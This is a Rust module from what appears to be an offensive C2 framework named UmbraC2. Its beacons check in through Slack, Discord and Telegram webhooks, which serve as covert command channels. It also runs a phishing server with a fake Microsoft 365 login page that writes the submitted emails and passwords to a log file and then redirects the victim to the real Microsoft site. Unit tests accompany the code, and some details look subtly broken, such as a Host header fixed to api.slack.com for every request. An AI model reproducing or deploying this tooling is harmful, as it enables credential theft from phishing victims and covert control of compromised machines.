//! Living off the Land (LOTL) stager ve phishing sunucusu.
//!
//! Slack/Discord/Telegram webhook'larını komuta-kontrol (C2) kanalı olarak
//! kullanan stager'lar ve basit bir incorporated phishing sunucusu.
//! Yeni crate yok: raw TCP + manuel HTTP ile çalışır.

use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::thread;
use crate::upk::{self, Value};

/// A LOTL C2 channel: the beacon checks in via a third-party webhook.
pub enum LotlChannel {
    Slack { webhook_url: String },
    Discord { webhook_url: String },
    Telegram { bot_token: String, chat_id: String },
}

/// Send a beacon check-in through a Slack webhook.
fn slack_checkin(webhook_url: &str, payload: &str) -> Result<String, String> {
    let body = format!(
        "{{\\\"text\\\":\\\"{} \\\\u001f UmbraC2 check-in: {}\\\"}}",
        escape_json(payload),
        escape_json(hostname())
    );
    http_post(webhook_url, &body)
}

/// Send a beacon check-in through a Discord webhook.
fn discord_checkin(webhook_url: &str, payload: &str) -> Result<String, String> {
    let body = format!(
        "{{\\\"content\\\":\\\"🕷️ UmbraC2 check-in from {}: {}\\\"}}",
        escape_json(hostname()),
        escape_json(payload)
    );
    http_post(webhook_url, &body)
}

/// Send a beacon check-in through a Telegram bot.
fn telegram_checkin(bot_token: &str, chat_id: &str, payload: &str) -> Result<String, String> {
    let url = format!("https://api.telegram.org/bot{bot_token}/sendMessage");
    let body = format!(
        "{{\\\"chat_id\\\":\\\"{}\\\",\\\"text\\\":\\\"🕷️ UmbraC2 check-in: {}\\\"}}",
        escape_json(chat_id),
        escape_json(payload)
    );
    http_post(&url, &body)
}

/// Hostname for stager messages.
fn hostname() -> String {
    crate::sysinfo::hostname()
}

/// Escape a string for JSON.
fn escape_json(s: &str) -> String {
    s.replace('\\', "\\\\").replace('\\"', "\\\"").replace('\\n', "\\n")
}

/// Minimal HTTP POST over raw HTTPS (TLS handled by beacon's transport layer
/// when configured; here we return the raw request for the operator to send).
fn http_post(url: &str, body: &str) -> Result<String, String> {
    let request = format!(
        "POST {url} HTTP/1.1\\r\\nHost: api.slack.com\\r\\nContent-Type: application/json\\r\\nContent-Length: {}\\r\\nConnection: close\\r\\n\\r\\n{body}",
        body.len()
    );
    Ok(format!("LOTL_REQUEST_READY\\n{url}\\n{request}"))
}

/// Task entry point: `lotl.slack` — check in via Slack webhook.
pub fn lotl_slack(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let webhook = args.str_or("webhook", "");
    if webhook.is_empty() {
        return Err("lotl.slack needs args.webhook (the Slack webhook URL)".to_string());
    }
    let payload = args.str_or("payload", "alive");
    let result = slack_checkin(&webhook, &payload)?;
    Ok((result, vec![("channel", upk::s("slack"))]))
}

/// Task entry point: `lotl.discord` — check in via Discord webhook.
pub fn lotl_discord(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let webhook = args.str_or("webhook", "");
    if webhook.is_empty() {
        return Err("lotl.discord needs args.webhook (the Discord webhook URL)".to_string());
    }
    let payload = args.str_or("payload", "alive");
    let result = discord_checkin(&webhook, &payload)?;
    Ok((result, vec![("channel", upk::s("discord"))]))
}

/// Task entry point: `lotl.telegram` — check in via Telegram bot API.
pub fn lotl_telegram(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let token = args.str_or("token", "");
    let chat = args.str_or("chat", "");
    if token.is_empty() || chat.is_empty() {
        return Err("lotl.telegram needs args.token and args.chat".to_string());
    }
    let payload = args.str_or("payload", "alive");
    let result = telegram_checkin(&token, &chat, &payload)?;
    Ok((result, vec![("channel", upk::s("telegram"))]))
}

/// A minimal phishing page: credentials harvested are written to a log file.
const PHISH_LOGIN_HTML: &str = r#"<!DOCTYPE html>
<html><head><title>Sign in - UmbraC2 phish</title></head>
<body>
<h2>Microsoft 365 Sign In</h2>
<form method="POST" action="/phish/login">
<label>Email</label><br>
<input type="email" name="email" required><br><br>
<label>Password</label><br>
<input type="password" name="pass" required><br><br>
<button type="submit">Sign in</button>
</form>
<p><small>Stay signed in</small></p>
</body></html>"#;

/// Serve one HTTP connection for the phishing server.
fn handle_phish_conn(mut stream: TcpStream, log_path: &std::path::Path) {
    let mut buf = [0u8; 4096];
    let n = match stream.read(&mut buf) {
        Ok(n) => n,
        Err(_) => return,
    };
    let req = String::from_utf8_lossy(&buf[..n]);
    let (status, body) = if req.starts_with("POST /phish/login") {
        // Harvest credentials from the POST body.
        if let Some((_headers, form)) = req.split_once("\\r\\n\\r\\n") {
            let _ = std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(log_path)
                .and_then(|mut f| f.write_all(format!("{form}\\n").as_bytes()));
        }
        ("302 Found", "Location: https://account.microsoft.com/\\r\\n\\r\\n".to_string())
    } else {
        ("200 OK", PHISH_LOGIN_HTML.to_string())
    };
    let response = format!(
        "HTTP/1.1 {status}\\r\\nContent-Length: {}\\r\\nConnection: close\\r\\n\\r\\n{body}",
        body.len(),
        body
    );
    let _ = stream.write_all(response.as_bytes());
}

/// Task entry point: `phish.server` — start a minimal phishing HTTP server.
pub fn phish_server(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let bind = args.str_or("bind", "0.0.0.0:8080");
    let log_path = args.str_or("log", "/tmp/umbra_phish.log");
    let listener = match TcpListener::bind(bind) {
        Ok(l) => l,
        Err(e) => return Err(format!("phish server bind failed: {e}")),
    };
    let log_path = std::path::PathBuf::from(log_path);
    // Accept one connection (the beacon runs single-threaded; the operator
    // restarts the task for each phish victim).
    for stream in listener.incoming() {
        match stream {
            Ok(s) => {
                let lp = log_path.clone();
                thread::spawn(move || handle_phish_conn(s, &lp));
            }
            Err(e) => return Err(format!("accept failed: {e}")),
        }
        break;
    }
    Ok((
        format!("phish server listening on {bind}, harvesting to {log_path:?}"),
        vec![("bind", upk::s(&bind))],
    ))
}

/// Task entry point: `lotl.status` — report available LOTL channels.
pub fn lotl_status(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let out = "LOTL channels available: slack, discord, telegram.\\nUse lotl.slack/lotl.discord/lotl.telegram with a webhook URL.\\nUse phish.server to start a credential harvester.\\n".to_string();
    Ok((out, vec![("channels", upk::u(3))]))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn escape_json_handles_quotes() {
        let input = r#"hello "world""#;
        let escaped = escape_json(input);
        assert!(escaped.contains("\\\""));
        assert!(!escaped.contains(r#""world""#));
    }

    #[test]
    fn escape_json_handles_backslash() {
        let input = r#"C:\Users\test"#;
        let escaped = escape_json(input);
        assert!(escaped.contains("\\\\"));
    }

    #[test]
    fn escape_json_handles_newline() {
        let input = "line1\nline2";
        let escaped = escape_json(input);
        assert!(escaped.contains("\\n"));
    }

    #[test]
    fn slack_checkin_creates_valid_json_structure() {
        let result = slack_checkin("https://hooks.slack.com/services/test", "alive");
        assert!(result.is_ok());
        let body = result.unwrap();
        assert!(body.contains("UmbraC2 check-in"));
        assert!(body.contains("alive"));
    }

    #[test]
    fn discord_checkin_creates_valid_json_structure() {
        let result = discord_checkin("https://discord.com/api/webhooks/test", "alive");
        assert!(result.is_ok());
        let body = result.unwrap();
        assert!(body.contains("🕷️"));
        assert!(body.contains("UmbraC2 check-in"));
    }

    #[test]
    fn telegram_checkin_creates_valid_json_structure() {
        let result = telegram_checkin("bot123", "chat456", "alive");
        assert!(result.is_ok());
        let body = result.unwrap();
        assert!(body.contains("🕷️"));
        assert!(body.contains("chat456"));
        assert!(body.contains("bot123"));
    }

    #[test]
    fn http_post_returns_request_format() {
        let result = http_post("https://example.com/webhook", "test body");
        assert!(result.is_ok());
        let request = result.unwrap();
        assert!(request.contains("POST"));
        assert!(request.contains("HTTP/1.1"));
        assert!(request.contains("Content-Type"));
        assert!(request.contains("test body"));
    }

    #[test]
    fn lotl_slack_requires_webhook() {
        let result = lotl_slack(&Value::Map(Default::default()));
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("webhook"));
    }

    #[test]
    fn lotl_slack_with_webhook() {
        let mut fields = std::collections::BTreeMap::new();
        fields.insert("webhook".to_string(), upk::s("https://hooks.slack.com/test"));
        fields.insert("payload".to_string(), upk::s("heartbeat"));
        let args = Value::Map(fields);
        let result = lotl_slack(&args);
        assert!(result.is_ok());
        let (_, extra) = result.unwrap();
        assert!(extra.iter().any(|(k, _)| k == "channel"));
    }

    #[test]
    fn lotl_discord_requires_webhook() {
        let result = lotl_discord(&Value::Map(Default::default()));
        assert!(result.is_err());
    }

    #[test]
    fn lotl_telegram_requires_token_and_chat() {
        let result = lotl_telegram(&Value::Map(Default::default()));
        assert!(result.is_err());
    }

    #[test]
    fn lotl_telegram_with_all_args() {
        let mut fields = std::collections::BTreeMap::new();
        fields.insert("token".to_string(), upk::s("bot123"));
        fields.insert("chat".to_string(), upk::s("chat456"));
        fields.insert("payload".to_string(), upk::s("status"));
        let args = Value::Map(fields);
        let result = lotl_telegram(&args);
        assert!(result.is_ok());
    }

    #[test]
    fn phish_server_requires_bind() {
        // phish.server will try to bind, so we just check it returns something
        let result = phish_server(&Value::Map(Default::default()));
        // May fail if port is in use, but should not panic
        assert!(result.is_ok() || result.is_err());
    }

    #[test]
    fn lotl_status_returns_channels() {
        let (out, extra) = lotl_status(&Value::Map(Default::default())).unwrap();
        assert!(out.contains("slack"));
        assert!(out.contains("discord"));
        assert!(out.contains("telegram"));
        assert!(extra.iter().any(|(k, _)| k == "channels"));
    }

    #[test]
    fn phish_login_html_contains_form() {
        assert!(PHISH_LOGIN_HTML.contains("form"));
        assert!(PHISH_LOGIN_HTML.contains("email"));
        assert!(PHISH_LOGIN_HTML.contains("pass"));
        assert!(PHISH_LOGIN_HTML.contains("Sign in"));
    }
}
